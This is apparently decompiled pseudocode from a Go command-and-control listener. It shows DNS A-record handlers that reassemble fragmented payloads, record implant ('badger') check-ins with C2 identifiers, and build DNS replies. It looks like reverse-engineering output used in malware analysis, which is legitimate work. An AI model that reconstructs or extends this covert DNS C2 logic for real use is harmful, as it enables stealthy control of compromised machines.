  v159 = (time.Time)time.Now(v34);
  v123 = v159;
  if ( (v159.wall & 0x8000000000000000LL) != 0LL )
  {
    v123.ext = ((2 * v159.wall) >> 31) + 0xDD7B17F80LL;
    v123.wall = v123.wall & 0x3FFFFFFF;
  }
  v123.loc = nullptr;
  v165.wall = v123.wall;
  v165.ext = v123.ext;
  v165.loc = nullptr;
  v156.str = (uint8 *)"01-02-2006 15:04:05";
  v156.len = 19;
  v157 = time.Time.Format(v165, v156);
  v119 = runtime.convTstring(v157.str, v157.len);
  v35 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, qword_B590B0, *v104, v104[1]);
  if ( (RTYPE *)*v35 != &`RTYPE_map[string]interface {}` )
    runtime.panicdottypeE(*v35, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
  v36 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v35[1], "b_seen", 6);
  *v36 = &RTYPE_string;
  if ( dword_B89DB0 != 0 )
  {
    v38 = runtime.gcWriteBarrier2();
    v37 = v119;
    *v38 = (void *)v119;
    v38[1] = (void *)v36[1];
  }
  else
  {
    v37 = v119;
  }
  v36[1] = v37;
  v119 = runtime.convTstring(a10, a11);
  v39 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, qword_B590B0, *v104, v104[1]);
  if ( (RTYPE *)*v39 != &`RTYPE_map[string]interface {}` )
    runtime.panicdottypeE(*v39, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
  v40 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v39[1], "b_c2", 4);
  *v40 = &RTYPE_string;
  if ( dword_B89DB0 != 0 )
  {
    v42 = runtime.gcWriteBarrier2();
    v41 = v119;
    *v42 = (void *)v119;
    v42[1] = (void *)v40[1];
  }
  else
  {
    v41 = v119;
  }
  v40[1] = v41;
  v119 = runtime.convTstring(a12, a13);
  v43 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, qword_B590B0, *v104, v104[1]);
  if ( (RTYPE *)*v43 != &`RTYPE_map[string]interface {}` )
    runtime.panicdottypeE(*v43, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
  v44 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v43[1], "b_c2_id", 7);
  *v44 = &RTYPE_string;
  if ( dword_B89DB0 != 0 )
  {
    v46 = runtime.gcWriteBarrier2();
    v45 = v119;
    *v46 = (void *)v119;
    v46[1] = (void *)v44[1];
  }
  else
  {
    v45 = v119;
  }
  v44[1] = v45;
  v47 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, qword_B590B0, *v104, v104[1]);
  if ( (RTYPE *)*v47 != &`RTYPE_map[string]interface {}` )
    runtime.panicdottypeE(*v47, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
  v48 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v47[1], "dead", 4);
  *v48 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v49 = (void *)v48[1];
    *runtime.gcWriteBarrier1() = v49;
  }
  v48[1] = &unk_B2D6C0;
  v116 = runtime.makemap_small(v48);
  v118 = runtime.makemap_small(v116);
  v50 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v116, *v104, v104[1]);
  *v50 = &`RTYPE_map[string]interface {}`;
  if ( dword_B89DB0 != 0 )
  {
    v52 = runtime.gcWriteBarrier2();
    v51 = v118;
    *v52 = (void *)v118;
    v52[1] = (void *)v50[1];
  }
  else
  {
    v51 = v118;
  }
  v50[1] = v51;
  v53 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v116, *v104, v104[1]);
  if ( (RTYPE *)*v53 != &`RTYPE_map[string]interface {}` )
    runtime.panicdottypeE(*v53, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
  v117 = v53[1];
  v54 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, qword_B590B0, *v104, v104[1]);
  if ( (RTYPE *)*v54 != &`RTYPE_map[string]interface {}` )
    runtime.panicdottypeE(*v54, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
  v55 = v54[1];
  memset(v136, 0, sizeof(v136));
  v56 = runtime.mapiterinit(&`RTYPE_map[string]interface {}`, v55, v136);
  while ( v136[0] != 0 )
  {
    v91 = *(_QWORD *)v136[1];
    v57 = *(_QWORD *)v136[0];
    v58 = *(_QWORD *)(v136[0] + 8LL);
    v105 = *(void **)(v136[1] + 8LL);
    v59 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v117, v57, v58);
    *v59 = v91;
    if ( dword_B89DB0 != 0 )
    {
      v61 = runtime.gcWriteBarrier2();
      v60 = v105;
      *v61 = v105;
      v61[1] = (void *)v59[1];
    }
    else
    {
      v60 = v105;
    }
    v59[1] = v60;
    v56 = runtime.mapiternext(v136);
  }
  v112 = runtime.makemap_small(v56);
  v62 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v112, "access", 6);
  *v62 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v63 = (void *)v62[1];
    *runtime.gcWriteBarrier1() = v63;
  }
  v62[1] = &unk_B2D6C8;
  v64 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v112, "status", 6);
  *v64 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v65 = (void *)v64[1];
    *runtime.gcWriteBarrier1() = v65;
  }
  v64[1] = &unk_B2D6C8;
  v66 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v112, "task", 4);
  *v66 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v67 = (void *)v66[1];
    *runtime.gcWriteBarrier1() = v67;
  }
  v66[1] = &unk_910AF0;
  v68 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v112, "badgers", 7);
  *v68 = &`RTYPE_map[string]interface {}`;
  if ( dword_B89DB0 != 0 )
  {
    v70 = runtime.gcWriteBarrier2();
    v69 = v116;
    *v70 = (void *)v116;
    v70[1] = (void *)v68[1];
  }
  else
  {
    v69 = v116;
  }
  v68[1] = v69;
  v71 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, qword_B590B0, *v104, v104[1]);
  if ( (RTYPE *)*v71 != &`RTYPE_map[string]interface {}` )
    runtime.panicdottypeE(*v71, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
  v72 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v71[1], "b_h_name", 8);
  if ( (RTYPE *)*v72 != &RTYPE_string )
    runtime.panicdottypeE(*v72, &RTYPE_string, &`RTYPE_interface {}`);
  v73 = (__int64 *)v72[1];
  v111 = *v73;
  v98 = v73[1];
  v74 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
  if ( (_DWORD)v74 != 0 )
    `sync.(*Mutex).unlockSlow`(&stru_B898E8, v74);
  v155 = ($B511AA0DF70ACE55A859CF99931F00A8 *)runtime.newobject(&RTYPE_$B511AA0DF70ACE55A859CF99931F00A8);
  v155->.F = (uintptr)main.dns_payload_body_handler.func1;
  if ( dword_B89DB0 != 0 )
  {
    v76 = runtime.gcWriteBarrier1();
    v75 = (void *)v112;
    *v76 = (void *)v112;
  }
  else
  {
    v75 = (void *)v112;
  }
  v155->.autotmp_80 = v75;
  runtime.newproc(v155);
  if ( v95 == 3 )
  {
    if ( main.process_badger_checkin((__int64)&a10, v104, v89, v90, v121, v102, v120, v103, v77, v111, v98)._1 != 0 )
    {
      v160 = runtime.stringtoslicebyte(0);
      result._0 = v160._0;
      result._1 = v160._1;
      result._2 = v160._2;
    }
    else
    {
      result._0 = 0;
      result._1 = 0;
      result._2 = 0;
    }
    result._3 = 1;
  }
  else
  {
    main.write_download_buffer(
      *v104,
      v104[1],
      v125,
      DWORD2(v125),
      v126,
      DWORD2(v126),
      v127,
      DWORD2(v127),
      v77,
      v111,
      v98);
    result._0 = runtime.newobject(&`RTYPE_[6]uint8`);
    *(_DWORD *)result._0 = 540028978;
    *(_WORD *)(result._0 + 4LL) = 19279;
    result._1 = 6;
    result._2 = 6;
    result._3 = 1;
  }
  return result;
}


/* ---- main.dns_payload_body_handler.func1  @ ./brute_listener_api.go:2116  ---- */


/* ---- main.handle_final_dnsA_requests  @ ./brute_listener_api.go:2140  ---- */
// main.handle_final_dnsA_requests
__int64 __golang main.handle_final_dnsA_requests(
        __int64 a1,
        __int64 a2,
        _QWORD *a3,
        _QWORD *a4,
        void *a5,
        __int64 a6,
        __int64 a7,
        __int64 a8,
        __int64 a9,
        __int64 a10,
        __int64 a11)
{
  __int64 v11; // r14
  _QWORD *v12; // rax
  _QWORD *v13; // rax
  unsigned __int64 v14; // rax
  _QWORD *v15; // rcx
  __int64 v16; // rdx
  unsigned __int64 v17; // rbx
  __int64 v18; // rdx
  __int64 v19; // rax
  unsigned __int64 v20; // rcx
  unsigned __int64 v21; // rsi
  __int64 v22; // rax
  __int64 v23; // rax
  __int64 v24; // rcx
  __int64 i; // rdx
  _QWORD *v26; // rax
  __int64 v27; // rbx
  __int64 v28; // rax
  uint8 *v29; // rcx
  void **v30; // r11
  __int64 v31; // rbx
  __int64 v32; // rax
  __int64 v33; // rbx
  __int64 v34; // r8
  __int64 v35; // r9
  __int64 v36; // r10
  __int64 v37; // r11
  __int64 v38; // rax
  __int64 v39; // rcx
  char *v40; // rdx
  char *v41; // rbx
  __int64 j; // rsi
  char v43; // al
  uint8 *v44; // rcx
  __int64 v45; // rax
  signed __int64 v46; // rdx
  uint8 *v47; // rdx
  void **v48; // r11
  _QWORD *v49; // rbx
  unsigned __int64 v50; // rdx
  __int64 v51; // r8
  __int64 v52; // rax
  unsigned __int64 v53; // rbx
  __int64 v54; // rcx
  void **v55; // r11
  unsigned __int64 v56; // rcx
  __int64 v57; // rcx
  void **v58; // r11
  __int64 result; // rax
  void **v60; // rax
  char *v61; // rdx
  char *v62; // rsi
  void *v63; // rdi
  void **v64; // r11
  void **v65; // rax
  void *v66; // rcx
  void **v67; // r11
  __int64 v68; // rax
  _QWORD *v69; // rax
  void *v70; // rcx
  void **v71; // r11
  _QWORD *v72; // rax
  __int64 v73; // rdx
  void **v74; // r11
  _QWORD *v75; // rax
  __int64 v76; // rcx
  void **v77; // r11
  __int64 v78; // rbx
  uint8 *v79; // rcx
  char v80; // al
  __int64 v81; // rax
  signed __int64 v82; // rdx
  uint8 *v83; // rdx
  void **v84; // r11
  _QWORD *v85; // rbx
  unsigned __int64 v86; // rdx
  __int64 v87; // r8
  __int64 v88; // rax
  unsigned __int64 v89; // rbx
  __int64 v90; // rcx
  void **v91; // r11
  unsigned __int64 v92; // rcx
  __int64 v93; // rcx
  void **v94; // r11
  _QWORD_x2 v95; // [rsp+10h] [rbp-278h]
  char v96; // [rsp+90h] [rbp-1F8h] BYREF
  signed __int64 v97; // [rsp+A8h] [rbp-1E0h]
  signed __int64 v98; // [rsp+B0h] [rbp-1D8h]
  __int64 v99; // [rsp+B8h] [rbp-1D0h]
  __int64 v100; // [rsp+C0h] [rbp-1C8h]
  __int64 v101; // [rsp+C8h] [rbp-1C0h]
  unsigned __int64 v102; // [rsp+D0h] [rbp-1B8h]
  __int64 v103; // [rsp+D8h] [rbp-1B0h]
  __int64 v104; // [rsp+E0h] [rbp-1A8h]
  __int64 v105; // [rsp+E8h] [rbp-1A0h]
  __int64 v106; // [rsp+F0h] [rbp-198h]
  char *v107; // [rsp+F8h] [rbp-190h]
  __int64 v108; // [rsp+100h] [rbp-188h]
  __int64 v109; // [rsp+108h] [rbp-180h]
  _QWORD_x2 v110; // [rsp+110h] [rbp-178h]
  uint8 *v111; // [rsp+120h] [rbp-168h]
  uint8 *v112; // [rsp+128h] [rbp-160h]
  __int64 v113; // [rsp+130h] [rbp-158h]
  __int64 v114; // [rsp+138h] [rbp-150h]
  _QWORD *v115; // [rsp+140h] [rbp-148h]
  __int64 v116; // [rsp+148h] [rbp-140h]
  void *v117; // [rsp+150h] [rbp-138h]
  char *v118; // [rsp+158h] [rbp-130h]
  __int64 v119; // [rsp+160h] [rbp-128h]
  __int64 v120; // [rsp+168h] [rbp-120h]
  `github.com/miekg/dns.A` *v121; // [rsp+170h] [rbp-118h]
  __int64 v122; // [rsp+178h] [rbp-110h]
  _QWORD *v123; // [rsp+180h] [rbp-108h]
  uint8 *v124; // [rsp+188h] [rbp-100h]
  `[16]uint8` *`p_[16]uint8`; // [rsp+190h] [rbp-F8h]
  `[16]uint8` *v126; // [rsp+198h] [rbp-F0h]
  __int128 v127; // [rsp+1A0h] [rbp-E8h] BYREF
  _QWORD v128[12]; // [rsp+1B0h] [rbp-D8h] BYREF
  __int64 v129[15]; // [rsp+210h] [rbp-78h]
  __int64 v130; // [rsp+2A0h] [rbp+18h]
  __int64 v131; // [rsp+2A0h] [rbp+18h]
  __int64 v132; // [rsp+2A8h] [rbp+20h]
  __int64 v133; // [rsp+2A8h] [rbp+20h]
  _QWORD *v134; // [rsp+2B0h] [rbp+28h]
  _QWORD *v135; // [rsp+2B0h] [rbp+28h]
  _QWORD *v136; // [rsp+2B8h] [rbp+30h]
  _QWORD *v137; // [rsp+2B8h] [rbp+30h]
  void *v138; // [rsp+2C0h] [rbp+38h]
  void *v139; // [rsp+2C0h] [rbp+38h]
  __int64 v140; // [rsp+2C8h] [rbp+40h]
  __int64 v141; // [rsp+2C8h] [rbp+40h]
  __int64 v142; // [rsp+2D0h] [rbp+48h]
  __int64 v143; // [rsp+2D0h] [rbp+48h]
  __int64 v144; // [rsp+2D8h] [rbp+50h]
  __int64 v145; // [rsp+2D8h] [rbp+50h]
  `struct { F uintptr; .autotmp_41 string }` *`p_struct { F uintptr; .autotmp_41 string }`; // 0:rax.8
  `github.com/miekg/dns.A` *`p_github.com/miekg/dns.A`; // 0:rax.8
  `github.com/miekg/dns.A` *v148; // 0:rax.8
  _2__QWORDs v149; // 0:kr00_16.16
  _2__QWORDs v150; // 0:kr10_16.16
  _2__QWORDs v151; // 0:kr60_16.16
  _3__QWORDs v152; // 0:kr20_24.24
  _4__QWORDs v153; // 0:kr40_32.32

  while ( (unsigned __int64)&v96 <= *(_QWORD *)(v11 + 16) )
  {
    v131 = a1;
    v133 = a2;
    v135 = a3;
    v137 = a4;
    v139 = a5;
    v141 = a6;
    v143 = a7;
    v145 = a8;
    runtime.morestack_noctxt(a1);
    a1 = v131;
    a2 = v133;
    a3 = v135;
    a4 = v137;
    a5 = v139;
    a6 = v141;
    a7 = v143;
    a8 = v145;
  }
  v136 = a4;
  v140 = a6;
  v134 = a3;
  v138 = a5;
  v144 = a8;
  v142 = a7;
  v130 = a1;
  v132 = a2;
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B89900, 0, 1) != 0 )
  {
    `sync.(*Mutex).lockSlow`(&stru_B89900);
    a7 = v142;
    a8 = v144;
  }
  v12 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, qword_B59088, a7, a8);
  if ( (RTYPE *)*v12 != &`RTYPE_map[string]interface {}` )
    runtime.panicdottypeE(*v12, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
  v13 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v12[1], "fragments", 9);
  if ( (RTYPE *)*v13 != &`RTYPE_map[int]string` )
    runtime.panicdottypeE(*v13, &`RTYPE_map[int]string`, &`RTYPE_interface {}`);
  v124 = (uint8 *)v13[1];
  memset(v128, 0, sizeof(v128));
  runtime.mapiterinit(&`RTYPE_map[int]string`, v124, v128);
  v14 = 0;
  v15 = &unk_B89820;
  v16 = 0;
  while ( v128[0] != 0 )
  {
    v17 = v16 + 1;
    v18 = *(_QWORD *)v128[0];
    if ( v14 < v17 )
    {
      v103 = *(_QWORD *)v128[0];
      v19 = runtime.growslice(1, &RTYPE_int);
      v18 = v103;
      v21 = v20;
      v15 = (_QWORD *)v19;
      v14 = v21;
    }
    v115 = v15;
    v101 = v17;
    v102 = v14;
    v15[v17 - 1] = v18;
    runtime.mapiternext(v128);
    v14 = v102;
    v15 = v115;
    v16 = v101;
  }
  v123 = v15;
  v101 = v16;
  v22 = runtime.convTslice(v15, v16, v14);
  sort.Sort(`go.itab.*sort.IntSlice,*sort.Interface`, v22);
  v23 = 0;
  v24 = 0;
  for ( i = 0; ; i = v149._0 )
  {
    v104 = v24;
    v116 = i;
    if ( v23 >= v101 )
      break;
    v109 = v23;
    v26 = (_QWORD *)runtime.mapaccess1_fast64(&`RTYPE_map[int]string`, v124, v123[v23]);
    v149 = runtime.concatstring2(0, v116, v104, *v26, v26[1]);
    v24 = v149._1;
    v23 = v109 + 1;
  }
  runtime.mapdelete_faststr(&`RTYPE_map[string]interface {}`, qword_B59088, v142, v144);
  v27 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B89900, 1);
  if ( (_DWORD)v27 != 0 )
    `sync.(*Mutex).unlockSlow`(&stru_B89900, v27);
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
  if ( byte_B89829 != 0 )
  {
    v127 = 0;
    v28 = runtime.convT64(v104);
    *(_QWORD *)&v127 = &RTYPE_int;
    *((_QWORD *)&v127 + 1) = v28;
    v150 = fmt.Sprintf("DNS-A: All chunks assembled. %d bytes received", 46, &v127, 1, 1);
    v109 = v150._1;
    v124 = (uint8 *)v150._0;
    `p_struct { F uintptr; .autotmp_41 string }` = (`struct { F uintptr; .autotmp_41 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_41 string }`);
    `p_struct { F uintptr; .autotmp_41 string }`->.F = (uintptr)main.handle_final_dnsA_requests.func1;
    `p_struct { F uintptr; .autotmp_41 string }`->.autotmp_41.len = v109;
    if ( dword_B89DB0 != 0 )
    {
      v30 = runtime.gcWriteBarrier1();
      v29 = v124;
      *v30 = v124;
    }
    else
    {
      v29 = v124;
    }
    `p_struct { F uintptr; .autotmp_41 string }`->.autotmp_41.str = v29;
    runtime.newproc(`p_struct { F uintptr; .autotmp_41 string }`);
  }
  v31 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
  if ( (_DWORD)v31 != 0 )
    `sync.(*Mutex).unlockSlow`(&stru_B898E8, v31);
  v152 = runtime.stringtoslicebyte(0);
  v122 = v152._0;
  v109 = v152._1;
  v108 = v152._2;
  v151 = ((_2__QWORDs (__golang *)(__int64))*(_QWORD *)(v130 + 48))(v132);
  v32 = (*(__int64 (__golang **)(_QWORD))(v151._0 + 32LL))(v151._1);
  qmemcpy(v129, v136, 112);
  v153 = main.dns_payload_body_handler(
           v122,
           v109,
           v108,
           v32,
           v33,
           v34,
           v35,
           v36,
           v37,
           v129[0],
           v129[1],
           v129[2],
           v129[3]);
  if ( LOBYTE(v153._3) != 0 && v153._0 != 0 )
  {
    v107 = (char *)v153._2;
    v106 = v153._1;
    v118 = (char *)v153._0;
    v38 = runtime.makemap_small(v153._0);
    v117 = (void *)v38;
    v39 = v106;
    v40 = v118;
    v41 = v107;
    for ( j = 0; ; j = v105 + 1 )
    {
      v107 = v41;
      v106 = v39;
      v118 = v40;
      if ( v39 < 254 )
        break;
      v105 = j;
      v60 = (void **)runtime.mapassign_fast64(&`RTYPE_map[int][]uint8`, v38, j);
      v60[1] = (void *)254;
      v61 = v107;
      v60[2] = v107;
      v62 = v61 - 254;
      v63 = v118;
      v40 = &v118[((254 - (__int64)v61) >> 63) & 0xFE];
      if ( dword_B89DB0 != 0 )
      {
        v64 = runtime.gcWriteBarrier2();
        *v64 = v63;
        v64[1] = *v60;
      }
      *v60 = v63;
      v39 = v106 - 254;
      v38 = (__int64)v117;
      v41 = v62;
    }
    v65 = (void **)runtime.mapassign_fast64(&`RTYPE_map[int][]uint8`, v38, j);
    v65[1] = (void *)v106;
    v65[2] = v107;
    if ( dword_B89DB0 != 0 )
    {
      v67 = runtime.gcWriteBarrier2();
      v66 = v118;
      *v67 = v118;
      v67[1] = *v65;
    }
    else
    {
      v66 = v118;
    }
    *v65 = v66;
    v68 = (unsigned int)__sync_val_compare_and_swap((volatile signed __int32 *)&stru_B89900, 0, 1);
    if ( (_DWORD)v68 != 0 )
      `sync.(*Mutex).lockSlow`(&stru_B89900);
    v120 = runtime.makemap_small(v68);
    v69 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v120, "fragments", 9);
    *v69 = &`RTYPE_map[int][]uint8`;
    if ( dword_B89DB0 != 0 )
    {
      v71 = runtime.gcWriteBarrier2();
      v70 = v117;
      *v71 = v117;
      v71[1] = (void *)v69[1];
    }
    else
    {
      v70 = v117;
    }
    v69[1] = v70;
    v119 = runtime.convTstring(a10, a11);
    v72 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v120, "randnum", 7);
    *v72 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v74 = runtime.gcWriteBarrier2();
      v73 = v119;
      *v74 = (void *)v119;
      v74[1] = (void *)v72[1];
    }
    else
    {
      v73 = v119;
    }
    v72[1] = v73;
    v75 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, qword_B59090, v142, v144);
    *v75 = &`RTYPE_map[string]interface {}`;
    if ( dword_B89DB0 != 0 )
    {
      v77 = runtime.gcWriteBarrier2();
      v76 = v120;
      *v77 = (void *)v120;
      v77[1] = (void *)v75[1];
    }
    else
    {
      v76 = v120;
    }
    v75[1] = v76;
    v78 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B89900, 1);
    if ( (_DWORD)v78 != 0 )
      `sync.(*Mutex).unlockSlow`(&stru_B89900, v78);
    v114 = v136[8];
    v100 = v136[9];
    v126 = (`[16]uint8` *)runtime.newobject(&`RTYPE_[16]uint8`);
    v110 = net.parseIP(v114, v100);
    v79 = (uint8 *)v126;
    *(_QWORD_x2 *)v126 = v110;
    if ( v80 != 0 )
    {
      v81 = 16;
    }
    else
    {
      v81 = 0;
      v79 = nullptr;
    }
    v98 = v81;
    v112 = v79;
    v148 = (`github.com/miekg/dns.A` *)runtime.newobject(&`RTYPE_github.com/miekg/dns.A`);
    v148->Hdr.Name.len = v140;
    if ( dword_B89DB0 != 0 )
      *runtime.gcWriteBarrier1() = v138;
    v148->Hdr.Name.str = (uint8 *)v138;
    v148->Hdr.Rrtype = 1u;
    v148->Hdr.Class = 1u;
    v148->Hdr.Ttl = 60;
    v82 = v98;
    v148->A.len = v98;
    v148->A.cap = v82;
    if ( dword_B89DB0 != 0 )
    {
      v84 = runtime.gcWriteBarrier1();
      v83 = v112;
      *v84 = v112;
    }
    else
    {
      v83 = v112;
    }
    v148->A.array = v83;
    v85 = v134;
    v86 = v134[9] + 1LL;
    v87 = v134[8];
    if ( v134[10] < v86 )
    {
      v121 = v148;
      v88 = runtime.growslice(1, &`RTYPE_github.com/miekg/dns.RR`);
      v134[10] = v90;
      if ( dword_B89DB0 != 0 )
      {
        v91 = runtime.gcWriteBarrier2();
        *v91 = (void *)v88;
        v91[1] = (void *)v134[8];
      }
      v134[8] = v88;
      v87 = v88;
      v148 = v121;
      v92 = v89;
      v85 = v134;
      v86 = v92;
    }
    v85[9] = v86;
    v93 = 16 * (v86 - 1);
    *(_QWORD *)(v87 + v93) = `go.itab.*dns.A,*dns.RR`;
    if ( dword_B89DB0 != 0 )
    {
      v94 = runtime.gcWriteBarrier2();
      *v94 = v148;
      v94[1] = *(void **)(v87 + v93 + 8);
    }
    *(_QWORD *)(v87 + v93 + 8) = v148;
    result = (*(__int64 (__golang **)(__int64))(v130 + 80))(v132);
    if ( result != 0 )
      return runtime.newproc(off_895708);
  }
  else
  {
    v113 = v136[10];
    v99 = v136[11];
    `p_[16]uint8` = (`[16]uint8` *)runtime.newobject(&`RTYPE_[16]uint8`);
    v43 = ((__int64 (__golang *)(__int64, __int64))net.parseIP)(v113, v99);
    v110 = v95;
    v44 = (uint8 *)`p_[16]uint8`;
    *(_QWORD_x2 *)`p_[16]uint8` = v95;
    if ( v43 != 0 )
    {
      v45 = 16;
    }
    else
    {
      v45 = 0;
      v44 = nullptr;
    }
    v97 = v45;
    v111 = v44;
    `p_github.com/miekg/dns.A` = (`github.com/miekg/dns.A` *)runtime.newobject(&`RTYPE_github.com/miekg/dns.A`);
    `p_github.com/miekg/dns.A`->Hdr.Name.len = v140;
    if ( dword_B89DB0 != 0 )
      *runtime.gcWriteBarrier1() = v138;
    `p_github.com/miekg/dns.A`->Hdr.Name.str = (uint8 *)v138;
    `p_github.com/miekg/dns.A`->Hdr.Rrtype = 1u;
    `p_github.com/miekg/dns.A`->Hdr.Class = 1u;
    `p_github.com/miekg/dns.A`->Hdr.Ttl = 60;
    v46 = v97;
    `p_github.com/miekg/dns.A`->A.len = v97;
    `p_github.com/miekg/dns.A`->A.cap = v46;
    if ( dword_B89DB0 != 0 )
    {
      v48 = runtime.gcWriteBarrier1();
      v47 = v111;
      *v48 = v111;
    }
    else
    {
      v47 = v111;
    }
    `p_github.com/miekg/dns.A`->A.array = v47;
    v49 = v134;
    v50 = v134[9] + 1LL;
    v51 = v134[8];
    if ( v134[10] < v50 )
    {
      v121 = `p_github.com/miekg/dns.A`;
      v52 = runtime.growslice(1, &`RTYPE_github.com/miekg/dns.RR`);
      v134[10] = v54;
      if ( dword_B89DB0 != 0 )
      {
        v55 = runtime.gcWriteBarrier2();
        *v55 = (void *)v52;
        v55[1] = (void *)v134[8];
      }
      v134[8] = v52;
      v51 = v52;
      `p_github.com/miekg/dns.A` = v121;
      v56 = v53;
      v49 = v134;
      v50 = v56;
    }
    v49[9] = v50;
    v57 = 16 * (v50 - 1);
    *(_QWORD *)(v51 + v57) = `go.itab.*dns.A,*dns.RR`;
    if ( dword_B89DB0 != 0 )
    {
      v58 = runtime.gcWriteBarrier2();
      *v58 = `p_github.com/miekg/dns.A`;
      v58[1] = *(void **)(v51 + v57 + 8);
    }
    *(_QWORD *)(v51 + v57 + 8) = `p_github.com/miekg/dns.A`;
    return (*(__int64 (__golang **)(__int64))(v130 + 80))(v132);
  }
  return result;
}


/* ---- main.handle_final_dnsA_requests.func1  @ ./brute_listener_api.go:2158  ---- */


/* ---- main.handle_final_dnsA_requests.func2  @ ./brute_listener_api.go:2190  ---- */
// main.handle_final_dnsA_requests.func2
__int64 __golang main.handle_final_dnsA_requests.func2(__int64 a1)
{
  __int64 v1; // r14
  char **v2; // r12
  __int64 v4; // [rsp-18h] [rbp-18h] BYREF
  _UNKNOWN *retaddr; // [rsp+0h] [rbp+0h] BYREF
  char v6; // [rsp+8h] [rbp+8h] BYREF

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v1 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  v2 = *(char ***)(v1 + 32);
  if ( v2 != nullptr && *v2 == &v6 )
    *v2 = (char *)&v4;
  return main.verbosity_logger((__int64)"DNS-A: Error writing response", 29);
}


/* ---- main.handle_existing_dnsA_requests  @ ./brute_listener_api.go:2202  ---- */
// main.handle_existing_dnsA_requests
__int64 __golang main.handle_existing_dnsA_requests(
        __int64 a1,
        __int64 a2,
        _QWORD *a3,
        _QWORD *a4,
        void *a5,
        __int64 a6,
        __int64 a7,
        __int64 a8,
        __int64 a9,
        void *a10,
        __int64 a11,
        __int128 a12,
        __int64 a13)
{
  __int64 v13; // r14
  _QWORD *v14; // rax
  __int64 v15; // rax
  _QWORD *v16; // rax
  _QWORD *v17; // rax
  __int64 *v18; // rdx
  __int64 v19; // rdx
  _QWORD *v20; // rax
  _QWORD *v21; // rax
  __int64 *v22; // rax
  __int64 v23; // rdx
  void **v24; // r11
  _QWORD *v25; // rax
  _QWORD *v26; // rax
  __int64 v27; // rdx
  __int64 i; // rax
  __int64 v29; // rbx
  uint8 *v30; // rcx
  char v31; // al
  __int64 v32; // rax
  uint8 *v33; // rdx
  void **v34; // r11
  _QWORD *v35; // rbx
  unsigned __int64 v36; // rdx
  __int64 v37; // r8
  __int64 v38; // rax
  unsigned __int64 v39; // rbx
  __int64 v40; // rcx
  void **v41; // r11
  unsigned __int64 v42; // rcx
  __int64 v43; // rcx
  void **v44; // r11
  __int64 v46; // rbx
  __int64 v47; // rcx
  __int64 v48; // r12
  __int64 v49; // r11
  __int64 v50; // rbx
  signed __int32 v51; // eax
  __int64 v52; // rax
  __int64 v53; // rax
  uint8 *v54; // rcx
  void **v55; // r11
  unsigned __int32 v56; // edx
  signed __int64 v57; // [rsp+60h] [rbp-110h]
  __int64 v58; // [rsp+68h] [rbp-108h]
  __int64 v59; // [rsp+70h] [rbp-100h]
  __int64 v60; // [rsp+78h] [rbp-F8h]
  __int64 v61; // [rsp+80h] [rbp-F0h]
  __int64 v62; // [rsp+88h] [rbp-E8h]
  __int64 v63; // [rsp+90h] [rbp-E0h] BYREF
  __int64 v64; // [rsp+98h] [rbp-D8h]
  __int64 v65; // [rsp+A0h] [rbp-D0h]
  _QWORD_x2 v66; // [rsp+A8h] [rbp-C8h]
  uint8 *v67; // [rsp+B8h] [rbp-B8h]
  __int64 v68; // [rsp+C0h] [rbp-B0h]
  uint8 *v69; // [rsp+C8h] [rbp-A8h]
  `github.com/miekg/dns.A` *v70; // [rsp+D0h] [rbp-A0h]
  __int64 v71; // [rsp+D8h] [rbp-98h]
